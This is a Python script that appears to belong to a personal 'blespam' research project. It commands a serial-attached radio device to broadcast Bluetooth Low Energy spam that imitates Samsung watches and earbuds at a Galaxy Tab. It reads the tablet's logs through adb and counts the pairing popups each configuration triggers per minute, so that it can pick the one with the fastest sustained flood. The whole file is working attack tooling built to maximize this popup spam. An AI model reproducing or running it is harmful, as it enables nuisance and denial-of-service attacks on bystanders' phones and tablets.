#!/usr/bin/env python3
"""ROUND 3 — maximize the sustained rate on the Galaxy Tab (R2: continuous holds flat ~8/min,
no clamp). Push the rate: bigger fixed cast, rolling (continuous fresh devices), earbud compare.
All CONTINUOUS, 8 min, per-minute decisions. Highest flat rate wins -> R4 long validation.
"""
import time, subprocess, serial, re
import serial.tools.list_ports as lp
TAB="R5GL556W7ZW"
ADB=r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY="ntfy.sh/gfhb-drones-48c5978f93e6d148"
LOG=r"C:\Users\Timot\SleazyCrow\tools\blespam-sustain\sam_research.log"
MINS=8
# (label, attack, cast)  continuous
CONFIGS=[("watch-fixed 0x0B cast3",0x0B,3),("watch-fixed 0x0B cast4",0x0B,4),
         ("watch-fixed 0x0B cast6",0x0B,6),("watch-ROLLING 0x0A cast4",0x0A,4),
         ("earbud-fixed 0x07 cast3",0x07,3)]
def ntfy(m,t="Samsung R3",p=None):
    try:
        a=["curl","-s","-m","15",NTFY,"-H",f"Title: {t}","-d",m]
        if p: a[5:5]=["-H",f"Priority: {p}"]
        subprocess.run(a,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except Exception: pass
def logln(s):
    print(s,flush=True)
    try:
        with open(LOG,"a",encoding="utf-8") as f: f.write(s+"\n")
    except Exception: pass
def sh(*a): subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
def out(*a): return subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.PIPE,text=True,errors="replace").stdout
def fr(p):
    b=bytes([0xAA,1,0,0,1,len(p)&0xFF,len(p)>>8])+p;x=0
    for z in b: x^=z
    return b+bytes([x])
_ser=None
def crow_ports(): return [p.device for p in lp.comports() if 'CH340' in (p.description or '') or 'VID_1A86' in (p.hwid or '')]
def open_crow():
    global _ser
    for P in crow_ports():
        try:
            s=serial.Serial(P,115200,timeout=0.3); time.sleep(2.8); s.reset_input_buffer()
            s.write(fr(bytes([0x79]))); s.flush(); time.sleep(0.6); d=s.read(200)
            if any(d[i]==0xDB for i in range(max(0,len(d)-2))): _ser=s; logln(f"[serial] Crow {P}"); return True
            s.close()
        except Exception: pass
    return False
def send(frame):
    global _ser
    for attempt in range(8):
        try:
            if _ser is None and not open_crow(): raise IOError("no crow")
            _ser.write(frame); _ser.flush(); time.sleep(0.3); return True
        except Exception as e:
            logln(f"[serial] fail {e}; reconnect {attempt+1}")
            try: _ser.close()
            except Exception: pass
            _ser=None
            if attempt==2: ntfy("SERIAL DOWN — unplug/replug the Crow; retrying.",p="high")
            time.sleep(20 if attempt>=2 else 3)
    return False
def fire(attack,cast): send(fr(bytes([0x7A,20,cast,0,4,45,0,0,0]))); send(fr(bytes([0x77,attack])))
def stop(): send(fr(bytes([0x78])))
def clean_rep():
    sh("shell","am","force-stop","com.google.android.gms"); sh("shell","svc","power","stayon","true")
    sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
    sh("shell","svc","bluetooth","disable"); time.sleep(3); sh("shell","svc","bluetooth","enable"); time.sleep(12)

logln(f"\n===== ROUND 3 rate {time.strftime('%H:%M:%S')} =====")
ntfy(f"ROUND 3 START: push the rate, {len(CONFIGS)} configs x {MINS}min continuous.")
if not open_crow(): ntfy("R3 abort: no Crow.",p="high"); raise SystemExit(1)
results=[]
for (label,attack,cast) in CONFIGS:
    logln(f"\n[{label}]"); clean_rep(); sh("logcat","-c")
    fire(attack,cast); t0=time.time()
    while time.time()-t0<MINS*60: time.sleep(10)
    stop()
    lc=out("logcat","-d","-v","time"); mins=[0]*(MINS+1)
    for ln in lc.splitlines():
        if "should trigger a half sheet" in ln.lower():
            m=re.match(r"\d\d-\d\d (\d\d):(\d\d):(\d\d)",ln)
            if m:
                sec=int(m.group(1))*3600+int(m.group(2))*60+int(m.group(3))
                bminute=int((sec-(int(time.strftime('%H',time.localtime(t0)))*3600+int(time.strftime('%M',time.localtime(t0)))*60+int(time.strftime('%S',time.localtime(t0)))))//60)
                if 0<=bminute<len(mins): mins[bminute]+=1
    total=sum(mins); rate=total/MINS; tail=sum(mins[max(0,MINS-3):MINS])
    msg=f"[{label}] {total} in {MINS}min = {rate:.1f}/min ; per-min={mins[:MINS]} ; tail={tail}"
    logln(msg); ntfy(msg); results.append((label,rate,tail,mins[:MINS])); stop(); time.sleep(5)
stop()
best=max(results,key=lambda r:r[1]) if results else None
summary=("ROUND 3 DONE. Fastest sustain: %s at %.1f/min. "%(best[0],best[1]) + " | ".join(f"{r[0].split()[0]}:{r[1]:.1f}" for r in results)) if best else "R3 no results."
logln(summary); ntfy(summary,p="high")
